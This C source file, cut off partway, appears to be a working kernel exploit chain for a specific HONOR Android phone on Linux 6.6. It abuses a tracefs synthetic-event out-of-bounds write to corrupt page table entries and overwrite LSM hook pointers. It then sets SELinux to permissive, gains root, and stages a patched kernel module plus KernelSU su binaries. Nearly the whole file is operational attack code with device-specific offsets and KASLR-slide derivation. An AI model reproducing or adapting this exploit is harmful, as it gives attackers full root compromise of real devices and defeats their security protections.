/* fast769c_f171.c - UNNUM-769c fastest complete chain ported to HONOR PTP-AN70
 * (Magic7 Pro, Android 16, 6.6.118-android15-8-gf17133276a57-abogki518694926-4k,
 * 4 KiB pages, VA_BITS=39).
 *
 * Port of AwesomeHyper/UNNUM-769c88155844 fast769c.c. Same vulnerability and
 * geometry, with f171-specific constants and post-root stages:
 *  - one synthetic event `ev long[] st; char[] s` is both the read-side
 *    neighbour oracle and the 128B OOB write;
 *  - one hist trigger with constant expressions (size*0+CONST) installed once;
 *  - 6.6 trace_marker caps a single write at TRACE_BUF_SIZE=1024, so each
 *    T-byte pad is split into 4 marker writes (event counts updated);
 *  - oracle T=4044: st copies 8B past the 28B event, s prints physical
 *    neighbour page offset 0; HIT probe(0) + one rotation probe(0) leaves the
 *    validated page at ring-list index 1 (matched on CPU6: TCPU=6);
 *  - write T=4048: 128B copy at ring 4076 = page tail 4B + neighbour offsets
 *    0..123 = PTE[0..14] + PTE[15] low32;
 *    payload V[0]=selinux_state page, V[1]=LSM hooks page, V[2..14]=zero page
 *    PTE, V[15]=0;
 *  - f171 physical constants: PA_BASE 0xa8000000; hooks page at link _text +
 *    0x1699000; selinux_state page +0x23ba000 (enforcing@0x418); zero page
 *    +0x2370000 (validated via /proc/self/pagemap PFN 0xaa370 = 0xaa370000);
 *  - scan region+0x418 for selinux_state word 0x00000101 from a neighbouring
 *    CPU (no stale TLB); validate four LSM hook pointers in the hook page:
 *    capability_hooks entry0/5 (+0xe0/+0x1a8) and selinux_hooks entry7/8
 *    (+0xc28/+0xc50), derive KASLR slide from cap_capable;
 *  - escalation: 6.6 has no static_call capable/capset keys, so rewrite the
 *    four hook pointers to bpf_lsm_capable/bpf_lsm_capset (KCFI type hashes
 *    match) and set selinux_state.enforcing=0; capset(full)+setresuid(0);
 *    hooks restored right after the gate;
 *  - gate: kopatch bundle manager.ko with the derived slide + init_module
 *    ("allow_shell=1") + ksuhook + stage ksud + features + launch manager;
 *  - repair round restores PTE[0..14]=zero-page PTE on the validated page and
 *    verifies via mprotect; tracefs is restored and enforcing=1 written back.
 * Env: NOLOAD=1 skips the gate; GATE_INIT_ONLY=1 runs kopatch+init_module and
 * stops; ORACLE_ONLY=1 stops after oracle/rotation; UNNUM_BUNDLE overrides the
 * bundle directory.
 *
 * Gate latency optimizations (2026-12-30):
 *  - kopatch uses minimal syms_min.txt (242 manager.ko symbols, identical KO);
 *  - skip 5.4MB ksud copy when /data/adb/ksud already has the bundle size;
 *  - skip `ksud install` when busybox/bootctl/resetprop already exist;
 *  - one `.feature_config` write + `ksud feature load` instead of 4 spawns;
 *  - skip force-stop when the manager is not running, hardcode its component
 *    (no resolve-activity), and launch only after tracefs cleanup so app
 *    startup load cannot stall synchronize_rcu_tasks_trace;
 *  - oracle defaults SPRAY_N=4096, SPRAY_B=256 (env-overridable with
 *    UNNUM_TCPU / UNNUM_SPRAY_N / UNNUM_SPRAY_B / UNNUM_RETRIES).
 */
#define _GNU_SOURCE
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <pthread.h>
#include <sched.h>
#include <signal.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/mman.h>
#include <sys/prctl.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/wait.h>
#include <sys/xattr.h>
#include <time.h>
#include <unistd.h>

#define TR          "/sys/kernel/tracing"
#define TRIG        TR "/events/kmem/rss_stat/trigger"
#define SYNTH       TR "/synthetic_events"
#define TRACE       TR "/trace"
#define TRACING_ON  TR "/tracing_on"
#define UHID        "/dev/uhid"
#define GATE_DIR    "/data/local/tmp/unnumf171"
#define GATE_BUNDLE GATE_DIR "/bundle"
#define GATE_MODULE_PATCHED GATE_DIR "/manager_patched.ko"

#ifndef TCPU
#define TCPU        6
#endif
#define SPRAY_N     4096
#define SPRAY_B     256
#define GROW_KB     11
#define ORACLE_T    4044
#define WRITE_T     4048
#define MAXP        32
#define PAD_MAX_CNT 1024   /* 6.6 TRACE_BUF_SIZE: single trace_marker write cap */
#define PAD_PAGE_EV 4      /* marker writes per 4080-byte ring page (3*1052 + 924) */
#define PAD_ORACLE_EV 4    /* marker writes for 4044 bytes (3*1052 + 888) */
#define PAD_WRITE_EV 4     /* marker writes for 4048 bytes (3*1052 + 892) */

/* f171 (HONOR PTP-AN70 6.6.118) physical base: _text physical 0xa8000000 */
#define PA_BASE     0xa8000000ULL
/* link-time offsets from _text (0xffffffc080000000) -> physical = PA_BASE + off */
#define OFF_PA_H    0x1699000ULL  /* capability_hooks / selinux_hooks page */
#define OFF_PA_S    0x23ba000ULL  /* selinux_state page (enforcing @ 0x418) */
#define OFF_PA_Z    0x2370000ULL  /* empty_zero_page */
#define HOOK_CAP_CAPABLE_OFF 0x0e0
#define HOOK_CAP_CAPSET_OFF  0x1a8
#define HOOK_SEL_CAPSET_OFF  0xc28
#define HOOK_SEL_CAPABLE_OFF 0xc50
#define SELINUX_ENFORCE_OFF  0x418
#define PTE_FLAGS_N 0x00e8000000000f43ULL
#define PTE_ZERO_FLAGS 0x0160000000000fc3ULL
#define LK_CAP_CAPABLE       0xffffffc08008dd70ULL
#define LK_CAP_CAPSET        0xffffffc080437cc0ULL
#define LK_SELINUX_CAPABLE   0xffffffc0800868b4ULL
#define LK_SELINUX_CAPSET    0xffffffc0801f23f4ULL
#define LK_BPF_LSM_CAPABLE   0xffffffc08015b080ULL
#define LK_BPF_LSM_CAPSET    0xffffffc0804b97fcULL
#define SLIDE_MIN 0ULL
#define SLIDE_MAX 0x4000000000ULL
#define SLIDE_ALIGN 0x200000ULL
#define UHID_OBJ_REQ 9264
#define UHID_INPUT_OFF 0x50

#ifndef __NR_init_module
#define __NR_init_module 105
#endif
#ifndef SYS_capset
#define SYS_capset 91
#endif

static int g_fail = 0;
static int g_reexec = 0;
static int g_tcpu = TCPU;
static int g_spray_n = SPRAY_N;
static int g_spray_b = SPRAY_B;
static int g_oracle_retries = 12;
static int g_pid = 0;
static uint8_t *g_pool = NULL;
static size_t g_pool_off = 0, g_pool_sz = 0;
static char g_mbuf[4096];
static int g_marker_fd = -1, g_on_fd = -1, g_stats_fd = -1;
static int g_uhid_fd = -1;
static uint64_t g_obj = 0, g_input_buf = 0;
static int g_orig_buf_kb = 1410;
static int g_kmalloc_was = 0;
static char g_stats_path[128];

/* keeper */
static int g_keeper_sock = -1;
static pid_t g_keeper_pid = -1;

/* spray mappings */
static uint8_t *g_sbase[MAXP];
static int g_scnt[MAXP];
static int g_scpu[MAXP];
static int g_sn = 0;

static long long g_t0 = 0;
static long long now_us(void) {
    struct timespec ts; clock_gettime(CLOCK_MONOTONIC, &ts);
    return (long long)ts.tv_sec * 1000000 + ts.tv_nsec / 1000;
}
static void logmsg(const char *fmt, ...) {
    va_list ap; va_start(ap, fmt);
    fprintf(stdout, "F769C +%lldus: ", g_t0 ? now_us() - g_t0 : 0);
    vfprintf(stdout, fmt, ap);
    fputc('\n', stdout);
    fflush(stdout);
    va_end(ap);
}
static void check(int cond, const char *name) {
    if (cond) logmsg("CHECK PASS %s", name);
    else { logmsg("CHECK FAIL %s", name); g_fail++; }
}
static void tmark(const char *name) { logmsg("TIMING %s", name); }

static int write_append(const char *path, const char *s) {
    int fd = open(path, O_WRONLY | O_APPEND);
    if (fd < 0) return -1;
    ssize_t n = write(fd, s, strlen(s));
    int e = errno; close(fd);
    if (n != (ssize_t)strlen(s)) { errno = e; return -1; }
    return 0;
}
static int write_plain(const char *path, const char *s) {
    int fd = open(path, O_WRONLY | O_TRUNC);
    if (fd < 0) return -1;
    ssize_t n = write(fd, s, strlen(s));
    int e = errno; close(fd);
    if (n != (ssize_t)strlen(s)) { errno = e; return -1; }
    return 0;
}
static int read_file(const char *path, char *buf, size_t sz) {
    int fd = open(path, O_RDONLY);
    if (fd < 0) return -1;
    ssize_t n = read(fd, buf, sz - 1);
    int e = errno; close(fd);
    if (n < 0) { errno = e; return -1; }
    buf[n] = 0;
    return (int)n;
}
static int pin_cpu(int cpu) {
    cpu_set_t set; CPU_ZERO(&set); CPU_SET(cpu, &set);
    return sched_setaffinity(0, sizeof(set), &set);
}
static void reset_trace_all(void) {
    int fd = open(TRACE, O_WRONLY | O_TRUNC);
    if (fd >= 0) close(fd);
}
static char g_cpu_trace[128];
static void reset_cpu7(void) {
    int fd = open(g_cpu_trace, O_WRONLY | O_TRUNC);
    if (fd >= 0) close(fd);
}
static void ts(int on) {
    char c = on ? '1' : '0';
    (void)pwrite(g_on_fd, &c, 1, 0);
}
static int stats(long *e, long *b) {
    char buf[512];
    ssize_t n = pread(g_stats_fd, buf, sizeof(buf) - 1, 0);
    if (n <= 0) return -1;
    buf[n] = 0;
    char *p = strstr(buf, "entries:"); *e = p ? strtol(p + 8, NULL, 10) : -1;
    p = strstr(buf, "bytes:"); *b = p ? strtol(p + 6, NULL, 10) : -1;
    return (*e >= 0 && *b >= 0) ? 0 : -1;
}
static int fault_page(void) {
    if (!g_pool || g_pool_off + 4096 > g_pool_sz) return -1;
    volatile uint8_t *p = g_pool + g_pool_off;
    g_pool_off += 4096;
    *p = 0x5a;
    return 0;
}
static void __attribute__((noinline)) touch_stack(int depth) {
    volatile char buf[4096];
    buf[0] = (char)depth; buf[4095] = (char)depth;
    if (depth > 0) touch_stack(depth - 1);
}
/* 6.6 caps a single trace_marker write at TRACE_BUF_SIZE=1024 bytes.
 * Fill T bytes with <=1024-byte writes (cnt=1024 -> 1052B event,
 * final remainder 124..1052 -> cnt=rem-26, or 24..116 -> cnt=rem-22). */
static int pad_big(int T) {
    int rem = T;
    while (rem > 1052) {
        int cnt = PAD_MAX_CNT;
        ssize_t n = write(g_marker_fd, g_mbuf, (size_t)cnt);
        if (n != cnt) { logmsg("pad_big T=%d cnt=%d rc=%zd errno=%d", T, cnt, n, errno); return -1; }
        rem -= 1052;
    }
    int cnt;
    if (rem >= 124 && rem <= 1052) cnt = rem - 26;
    else if (rem >= 24 && rem <= 116) cnt = rem - 22;
    else { logmsg("pad_big T=%d bad rem=%d", T, rem); return -1; }
    ssize_t n = write(g_marker_fd, g_mbuf, (size_t)cnt);
    if (n != cnt) { logmsg("pad_big T=%d cnt=%d rc=%zd errno=%d", T, cnt, n, errno); return -1; }
    return 0;
}

/* ---------------- keeper ---------------- */
static void keeper_child(int sock) {
    int nf = open("/dev/null", O_RDWR);
    if (nf >= 0) { dup2(nf, 0); dup2(nf, 1); dup2(nf, 2); if (nf > 2) close(nf); }
    sigset_t set; sigfillset(&set); sigprocmask(SIG_BLOCK, &set, NULL);
    prctl(PR_SET_NAME, "769c-keeper", 0, 0, 0);
    for (;;) {
        char cbuf[CMSG_SPACE(sizeof(int))];
        char b[8];
        struct iovec iov = { .iov_base = b, .iov_len = sizeof(b) };
        struct msghdr msg; memset(&msg, 0, sizeof(msg));
        msg.msg_iov = &iov; msg.msg_iovlen = 1;
        msg.msg_control = cbuf; msg.msg_controllen = sizeof(cbuf);
        ssize_t n = recvmsg(sock, &msg, 0);
        if (n <= 0) { pause(); continue; }
        if (b[0] == 'q') _exit(0);
    }
}
static void keeper_start(void) {
    int sv[2];
    if (socketpair(AF_UNIX, SOCK_DGRAM | SOCK_CLOEXEC, 0, sv) != 0) return;
    pid_t p = fork();
    if (p < 0) { close(sv[0]); close(sv[1]); return; }
    if (p == 0) { close(sv[0]); setsid(); keeper_child(sv[1]); _exit(0); }
    close(sv[1]);
    g_keeper_sock = sv[0]; g_keeper_pid = p;
    logmsg("keeper: started pid=%d", (int)p);
}
static int keeper_hold_fd(int fd) {
    if (g_keeper_sock < 0 || fd < 0) return -1;
    char b = 'f';
    struct iovec iov = { .iov_base = &b, .iov_len = 1 };
    char cbuf[CMSG_SPACE(sizeof(int))]; memset(cbuf, 0, sizeof(cbuf));
    struct msghdr msg; memset(&msg, 0, sizeof(msg));
    msg.msg_iov = &iov; msg.msg_iovlen = 1;
    msg.msg_control = cbuf; msg.msg_controllen = sizeof(cbuf);
    struct cmsghdr *cm = CMSG_FIRSTHDR(&msg);
    cm->cmsg_level = SOL_SOCKET; cm->cmsg_type = SCM_RIGHTS; cm->cmsg_len = CMSG_LEN(sizeof(int));
    memcpy(CMSG_DATA(cm), &fd, sizeof(int));
    ssize_t n = sendmsg(g_keeper_sock, &msg, 0);
    logmsg("keeper: hold fd=%d rc=%zd", fd, n);
    return n == 1 ? 0 : -1;
}
static void keeper_release(void) {
    if (g_keeper_sock >= 0) {
        char q = 'q';
        ssize_t sr = send(g_keeper_sock, &q, 1, 0);
        logmsg("keeper: release send_rc=%zd", sr);
        close(g_keeper_sock); g_keeper_sock = -1;
    }
    if (g_keeper_pid > 0) {
        int st = 0;
        for (int i = 0; i < 100; i++) {
            pid_t w = waitpid(g_keeper_pid, &st, WNOHANG);
            if (w == g_keeper_pid || w < 0) break;
            usleep(1000);
        }
        g_keeper_pid = -1;
    }
}
static void pause_retain(const char *why) {
    sigset_t set; sigfillset(&set); sigprocmask(SIG_BLOCK, &set, NULL);
    logmsg("PAUSE_RETAIN %s (parking)", why);
    for (;;) pause();
}

/* ---------------- spray threads ---------------- */
struct sp_arg { int cpu; int n; int idx; };
static void *spray_thread(void *p) {
    struct sp_arg *a = p;
    cpu_set_t s; CPU_ZERO(&s); CPU_SET(a->cpu, &s);
    sched_setaffinity(0, sizeof(s), &s);
    size_t len = (size_t)a->n * (2u << 20) + (2u << 20);
    uint8_t *raw = mmap(NULL, len, PROT_READ | PROT_WRITE,
                        MAP_PRIVATE | MAP_ANONYMOUS | MAP_NORESERVE, -1, 0);
    if (raw == MAP_FAILED) return NULL;
    uintptr_t base = ((uintptr_t)raw + (2u << 20) - 1) & ~(uintptr_t)((2u << 20) - 1);
    for (int i = 0; i < a->n; i++) {
        volatile uint8_t *q = (volatile uint8_t *)(base + (uintptr_t)i * (2u << 20));
        (void)*q;
    }
    g_sbase[a->idx] = (uint8_t *)base;
    g_scnt[a->idx] = a->n;
    g_scpu[a->idx] = a->cpu;
    return (void *)base;
}
static int spray_all_parallel(int n, int cpus_mask) {
    pthread_t th[8]; struct sp_arg args[8]; int nt = 0;
    g_sn = 0;
    for (int c = 0; c < 8; c++) {
        if (!(cpus_mask & (1 << c))) continue;
        args[nt].cpu = c; args[nt].n = n; args[nt].idx = g_sn++;
        if (pthread_create(&th[nt], NULL, spray_thread, &args[nt]) != 0) return -1;
        nt++;
    }
    for (int i = 0; i < nt; i++) pthread_join(th[i], NULL);
    for (int i = 0; i < g_sn; i++) if (!g_sbase[i]) return -1;
    return 0;
}
static int spray_one_cpu(int cpu, int n) {
    if (g_sn >= MAXP) return -1;
    struct sp_arg a = { .cpu = cpu, .n = n, .idx = g_sn };
    if (!spray_thread(&a)) return -1;
    g_sn++;
    return 0;
}

/* ---------------- leak ---------------- */
static uint64_t parse_kmalloc(const uint8_t *raw, size_t len) {
    size_t off = 16; uint64_t found = 0;
    while (off + 4 <= len) {
        uint32_t hdr; memcpy(&hdr, raw + off, 4);
        unsigned tl = hdr & 0x1f, td = hdr >> 5;
        size_t evlen = 0, doff = 0;
        if (tl == 0) { if (off + 8 > len) break; uint32_t dl; memcpy(&dl, raw + off + 4, 4); evlen = (size_t)dl + 4; doff = 8; }
        else if (tl <= 28) { evlen = (size_t)tl * 4 + 4; doff = 4; }
        else if (tl == 29) { if (td == 0) break; if (off + 8 > len) break; uint32_t dl; memcpy(&dl, raw + off + 4, 4); evlen = (size_t)dl + 4; off += evlen; continue; }
        else if (tl == 30) { if (off + 4 > len) break; off += 4; continue; }
        else if (tl == 31) { if (off + 8 > len) break; off += 8; continue; }
        else break;
        if (evlen < 8 || evlen > len - off) break;
        const uint8_t *p = raw + off + doff; size_t plen = evlen - doff;
        if (plen >= 40) {
            uint64_t ptr, req, alloc;
            memcpy(&ptr, p + 16, 8); memcpy(&req, p + 24, 8); memcpy(&alloc, p + 32, 8);
            if (req == UHID_OBJ_REQ && alloc == 16384 && (ptr >> 48) == 0xffff) found = ptr;
        }
        off += evlen;
    }
    return found;
}

/* ---------------- oracle / round ---------------- */
static char g_tbuf[65536];
static int read_trace_pipe(void) {
    char path[128]; snprintf(path, sizeof(path), TR "/per_cpu/cpu%d/trace_pipe", g_tcpu);
    int fd = open(path, O_RDONLY | O_NONBLOCK);
    if (fd < 0) return -1;
    int total = 0;
    for (int i = 0; i < 8 && total < (int)sizeof(g_tbuf) - 1; i++) {
        ssize_t n = read(fd, g_tbuf + total, sizeof(g_tbuf) - 1 - total);
        if (n > 0) { total += (int)n; continue; }
        break;
    }
    close(fd); g_tbuf[total] = 0; return total;
}
static int parse_oracle(uint8_t *out, int outsz) {
    char *p = strstr(g_tbuf, "s=");
    if (!p) return -1;
    p += 2; int n = 0;
    while (*p && *p != '\n' && n < outsz) out[n++] = (uint8_t)*p++;
    return n;
}
static uint32_t g_sig = 0;
static int uhid_write_payload(const void *q, size_t n) {
    errno = 0;
    ssize_t wn = write(g_uhid_fd, q, n);
    if (wn == -1 && errno == EOPNOTSUPP) return 0;
    logmsg("uhid write rc=%zd errno=%d", wn, errno);
    return -1;
}
static int set_oracle_payload(void) {
    uint64_t oq[16]; memset(oq, 0, sizeof(oq));
    oq[0] = 0xdeadbeef00000000ULL | 0xffffffffULL;
    return uhid_write_payload(oq, 128);
}
/* returns 1 completed (trace_pipe read done, rotation happened), 0 stats
 * mismatch (no rotation), -1 error. *is_sig set on completed probe. */
static int do_probe(int target, int *is_sig) {
    if (is_sig) *is_sig = 0;
    pin_cpu(g_tcpu);
    if (set_oracle_payload() != 0) return -1;
    reset_cpu7();
    ts(1);
    for (int p = 0; p < target; p++) if (pad_big(4080) != 0) { ts(0); return -1; }
    if (pad_big(ORACLE_T) != 0) { ts(0); return -1; }
    ts(0);
    long e, b;
    if (stats(&e, &b) != 0) return -1;
    long ee = (long)target * PAD_PAGE_EV + PAD_ORACLE_EV;
    long eb = 4080L * target + ORACLE_T;
    if (!(e == ee && b == eb)) return 0;
    ts(1);
    if (fault_page() != 0) { ts(0); return -1; }
    ts(0);
    long e2, b2;
    if (stats(&e2, &b2) != 0) return -1;
    if (!(e2 == ee + 1 && b2 == eb + 28)) return 0;
    int tn = read_trace_pipe();
    if (tn <= 0) return 0; /* no data read: treat as not completed */
    uint8_t ob[64]; int on = parse_oracle(ob, sizeof(ob));
    if (is_sig) *is_sig = (on == 4 && memcmp(ob, &g_sig, 4) == 0);
    if (getenv("ORACLE_DEBUG")) {
        char hex[160]; int hp = 0;
        for (int i = 0; i < on && i < 32 && hp < (int)sizeof(hex) - 3; i++)
            hp += snprintf(hex + hp, sizeof(hex) - hp, "%02x", ob[i]);
        hex[hp] = 0;
        logmsg("oracle dbg tn=%d on=%d sig=%d ob=[%s]",
               tn, on, is_sig ? *is_sig : -1, hex);
    }
    return 1;
}
static int do_oracle_completed(int target, int *is_sig, int tries) {
    for (int i = 0; i < tries; i++) {
        int r = do_probe(target, is_sig);
        if (r == 1) return 1;
        if (r < 0) return -1;
    }
    return 0;
}
static void pack_ptes(const uint64_t V[16], uint64_t q[16]) {
    q[0] = 0xffffffffULL | ((V[0] & 0xffffffffULL) << 32);
    for (int k = 1; k <= 14; k++)
        q[k] = ((V[k-1] >> 32) & 0xffffffffULL) | ((V[k] & 0xffffffffULL) << 32);
    q[15] = ((V[14] >> 32) & 0xffffffffULL);
}
/* OOB write round at ring-list index target (1).  returns 0 exact (+1/+28),
 * 1 no event (post==pre), 2 ambiguous, -1 pre mismatch/error. */
static int do_round(int target, const uint64_t q[16]) {
    pin_cpu(g_tcpu);
    if (uhid_write_payload(q, 128) != 0) return -1;
    reset_cpu7();
    ts(1);
    for (int p = 0; p < target; p++) if (pad_big(4080) != 0) { ts(0); return -1; }
    if (pad_big(WRITE_T) != 0) { ts(0); return -1; }
    ts(0);
    long e, b;
    if (stats(&e, &b) != 0) return -1;
    long ee = (long)target * PAD_PAGE_EV + PAD_WRITE_EV;
    long eb = 4080L * target + WRITE_T;
    if (!(e == ee && b == eb)) return -1;
    ts(1);
    if (fault_page() != 0) { ts(0); return -1; }
    ts(0);
    long e2, b2;
    if (stats(&e2, &b2) != 0) return -1;
    if (e2 == ee + 1 && b2 == eb + 28) return 0;
    if (e2 == ee && b2 == eb) return 1;
    return 2;
}

/* ---------------- cleanup (root child) ---------------- */
static void cleanup_tracefs(int orig_kb) {
    int ct = getenv("CLEANUP_TIMING") != NULL;
    long long ct0 = now_us();
    /* 1. remove hist via O_TRUNC (unreg_all: one sync) */
    { int fd = open(TRIG, O_WRONLY | O_TRUNC); if (fd >= 0) close(fd); }
    if (ct) { long long n = now_us(); logmsg("CLEANUP step1_hist=%lldus", n - ct0); ct0 = n; }
    /* 2. remove enable_event triggers (sm_ref -> 0) */
    int re1 = write_append(TRIG, "!enable_event:synthetic:ev");
    int re2 = write_append(TRIG, "!enable_event:kmem:kmalloc");
    if (ct) { long long n = now_us(); logmsg("CLEANUP step2_triggers=%lldus", n - ct0); ct0 = n; }
    /* 3. with sm_ref == 0 no trigger can re-enable the target events any more,
     *    so writing "0" to their enable file unregisters them if the trigger
     *    removal left them ENABLED (SOFT_DISABLED had been cleared by a
     *    background rss_stat event during the window above).  Race-free. */
    int ed = (write_plain(TR "/events/synthetic/ev/enable", "0") == 0);
    int kd = (write_plain(TR "/events/kmem/kmalloc/enable", "0") == 0);
    if (ct) { long long n = now_us(); logmsg("CLEANUP step3_enable=%lldus", n - ct0); ct0 = n; }
    /* 4. delete synth event (dance fallback if still ENABLED, e.g. as shell) */
    errno = 0;
    if (write_append(SYNTH, "!ev") != 0) {
        int e = errno;
        logmsg("cleanup: !ev failed errno=%d (re1=%d ed=%d), disable_event dance", e, re1, ed);
        (void)write_append(TRIG, "disable_event:synthetic:ev");
        fault_page();
        (void)write_append(TRIG, "!disable_event:synthetic:ev");
        (void)write_append(SYNTH, "!ev");
    }
    if (ct) { long long n = now_us(); logmsg("CLEANUP step4_delsynth=%lldus", n - ct0); ct0 = n; }
    /* 5. kmalloc event must be disabled again */
    {
        char eb[16];
        if (read_file(TR "/events/kmem/kmalloc/enable", eb, sizeof(eb)) > 0 && atoi(eb) != 0) {
            logmsg("cleanup: kmalloc still enabled (re2=%d kd=%d), disable_event dance", re2, kd);
            (void)write_append(TRIG, "disable_event:kmem:kmalloc");
            fault_page();
            (void)write_append(TRIG, "!disable_event:kmem:kmalloc");
        }
    }
    /* 5b. restore kmalloc enable if it was on before the chain */
    if (g_kmalloc_was) (void)write_plain(TR "/events/kmem/kmalloc/enable", "1");
    if (ct) { long long n = now_us(); logmsg("CLEANUP step5_kmalloc=%lldus", n - ct0); ct0 = n; }
    /* 6. restore ring size + reset + error_log */
    char b[32]; snprintf(b, sizeof(b), "%d", orig_kb);
    (void)write_plain(TR "/buffer_size_kb", b);
    reset_trace_all();
    { int fd = open(TR "/error_log", O_WRONLY | O_TRUNC); if (fd >= 0) close(fd); }
    if (ct) { long long n = now_us(); logmsg("CLEANUP step6_bufreset=%lldus", n - ct0); }
}

/* ---------------- f171 post-root: kopatch + init_module + ksuhook + ksud ---------------- */
static int copy_file_mode(const char *src, const char *dst, int mode) {
    int in = open(src, O_RDONLY | O_CLOEXEC);
    if (in < 0) return -1;
    int out = open(dst, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, mode);
    if (out < 0) { close(in); return -1; }
    char buf[65536]; int rc = 0;
    for (;;) {
        ssize_t n = read(in, buf, sizeof(buf));
        if (n < 0) { rc = -1; break; }
        if (n == 0) break;
        ssize_t off = 0;
        while (off < n) {
            ssize_t w = write(out, buf + off, (size_t)(n - off));
            if (w <= 0) { rc = -1; break; }
            off += w;
        }
        if (rc) break;
    }
    close(in); close(out);
    (void)chmod(dst, (mode_t)mode);
    return rc;
}
static int module_live(const char *name) {
    static char b[262144];
    int n = read_file("/proc/modules", b, sizeof(b) - 1);
    if (n <= 0) return 0;
    b[n] = 0;
    size_t l = strlen(name);
    for (char *p = b; *p; ) {
        if (!strncmp(p, name, l) && (p[l] == ' ' || p[l] == '\n' || p[l] == 0)) return 1;
        p = strchr(p, '\n');
        if (!p) break;
        p++;
    }
    return 0;
}
static int run_kopatch_f171(uint64_t slide, const char *bundle) {
    char ko[320], sym[320], kop[320], out[320], rel[128], slidestr[32];
    snprintf(ko, sizeof(ko), "%s/manager.ko", bundle);
    snprintf(sym, sizeof(sym), "%s/syms_min.txt", bundle);
    if (access(sym, R_OK) != 0) snprintf(sym, sizeof(sym), "%s/syms.txt", bundle);
    snprintf(kop, sizeof(kop), "%s/kopatch", bundle);
    snprintf(out, sizeof(out), "%s", GATE_MODULE_PATCHED);
    char rb[256] = {0};
    if (read_file("/proc/sys/kernel/osrelease", rb, sizeof(rb)) > 0) {
        size_t l = 0;
        while (rb[l] && rb[l] != '\n' && l + 1 < sizeof(rel)) { rel[l] = rb[l]; l++; }
        rel[l] = 0;
    } else snprintf(rel, sizeof(rel), "unknown");
    snprintf(slidestr, sizeof(slidestr), "0x%llx", (unsigned long long)slide);
    (void)unlink(out);
    pid_t p = fork();
    if (p == 0) {
        int fd = open(GATE_DIR "/kopatch.log", O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0600);
        if (fd >= 0) { dup2(fd, 1); dup2(fd, 2); if (fd > 2) close(fd); }
        setenv("PATH", "/system/bin:/system/xbin:/system_ext/bin", 1);
        setenv("ANDROID_ROOT", "/system", 1);
        setenv("ANDROID_DATA", "/data", 1);
        setenv("KO_PATCH_TRACK", "0", 1);
        setenv("KO_PATCH_SKIP_HB", "1", 1);
        char *av[] = { (char *)kop, (char *)ko, (char *)out, (char *)sym,
                       slidestr, rel, (char *)"--no-honor-abi", (char *)"--no-verify",
                       (char *)"--no-track", (char *)"--flavor", (char *)"kernelsu", NULL };
        execv(kop, av);
        _exit(127);
    }
    int st = 0;
    while (waitpid(p, &st, 0) < 0 && errno == EINTR) {}
    int code = WIFEXITED(st) ? WEXITSTATUS(st) : -1;
    struct stat ks; long sz = stat(out, &ks) == 0 ? (long)ks.st_size : -1;
    logmsg("GATE kopatch exit=%d out=%s size=%ld slide=%s rel=%s", code, out, sz, slidestr, rel);
    {
        char lb[2048]; int ln = read_file(GATE_DIR "/kopatch.log", lb, sizeof(lb));
        if (ln > 0) {
            for (char *q = lb; *q; q++) if (*q == '\n' || *q == '\r') *q = ' ';
            logmsg("GATE kopatch.log [%.240s]", lb);
        }
    }
    return (code == 0 && sz > 1000) ? 0 : -1;
}
static int load_ksuhook_f171(const char *bundle) {
    char path[320];
    snprintf(path, sizeof(path), "%s/ksuhook.ko", bundle);
    if (module_live("ksuhook")) { logmsg("GATE ksuhook already live"); return 0; }
    (void)mkdir("/data/adb", 0700);
    int fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0) { logmsg("GATE ksuhook open %s errno=%d", path, errno); return -1; }
    struct stat st;
    if (fstat(fd, &st) != 0 || st.st_size <= 0 || st.st_size > (4 << 20)) { close(fd); return -1; }
    size_t len = (size_t)st.st_size;
    uint8_t *buf = malloc(len);
    if (!buf) { close(fd); return -1; }
    size_t got = 0;
    while (got < len) { ssize_t r = read(fd, buf + got, len - got); if (r <= 0) break; got += (size_t)r; }
    close(fd);
    if (got != len) { free(buf); return -1; }
    int ofd = open("/data/adb/ksuhook.ko", O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0644);
    if (ofd >= 0) { size_t off = 0; while (off < len) { ssize_t w = write(ofd, buf + off, len - off); if (w <= 0) break; off += (size_t)w; } close(ofd); (void)chmod("/data/adb/ksuhook.ko", 0644); }
    errno = 0;
    long rc = syscall(__NR_init_module, buf, (unsigned long)len, "");
    int e = errno;
    free(buf);
    logmsg("GATE ksuhook init_module rc=%ld errno=%d len=%zu live=%d", rc, e, len, module_live("ksuhook"));
    if (rc == 0 || (rc == -1 && e == EEXIST)) {
        logmsg("GATE ksuhook loaded (init_module rc=%ld errno=%d)", rc, e);
        return 0;
    }
    if (access("/data/adb/ksud", X_OK) == 0) {
        pid_t p = fork();
        if (p == 0) {
            int dn = open("/dev/null", O_RDWR);
            if (dn >= 0) { dup2(dn, 1); dup2(dn, 2); if (dn > 2) close(dn); }
            execl("/system/bin/sh", "sh", "-c",
                  "PATH=/system/bin:/system/xbin; /data/adb/ksud insmod /data/adb/ksuhook.ko",
                  (char *)NULL);
            _exit(127);
        }
        if (p > 0) { int st2; while (waitpid(p, &st2, 0) < 0 && errno == EINTR) {} }
        if (module_live("ksuhook")) { logmsg("GATE ksuhook live (ksud insmod)"); return 0; }
    }
    logmsg("GATE ksuhook FAILED (non-fatal)");
    return -1;
}
static int stage_ksud_f171(const char *src) {
    (void)mkdir("/data/adb", 0700);
    (void)mkdir("/data/adb/ksu", 0700);
    (void)mkdir("/data/adb/ksu/bin", 0700);
    (void)mkdir("/data/adb/modules", 0700);
    struct stat ss, ds;
    int need_copy = 1;
    if (stat(src, &ss) == 0 && ss.st_size > 0 &&
        stat("/data/adb/ksud", &ds) == 0 && ds.st_size == ss.st_size)
        need_copy = 0;
    int rc = 0;
    if (need_copy) {
        rc = copy_file_mode(src, "/data/adb/ksud", 0755);
        if (rc != 0) { logmsg("GATE stage ksud FAIL rc=%d errno=%d", rc, errno); return rc; }
    }
    (void)unlink("/data/adb/ksu/bin/ksud");
    (void)unlink("/data/adb/ksu/bin/su");
    (void)symlink("/data/adb/ksud", "/data/adb/ksu/bin/ksud");
    (void)symlink("/data/adb/ksud", "/data/adb/ksu/bin/su");
    static const char label[] = "u:object_r:ksu_file:s0";
    errno = 0;
    int lr = lsetxattr("/data/adb/ksud", "security.selinux", label, sizeof(label), 0);
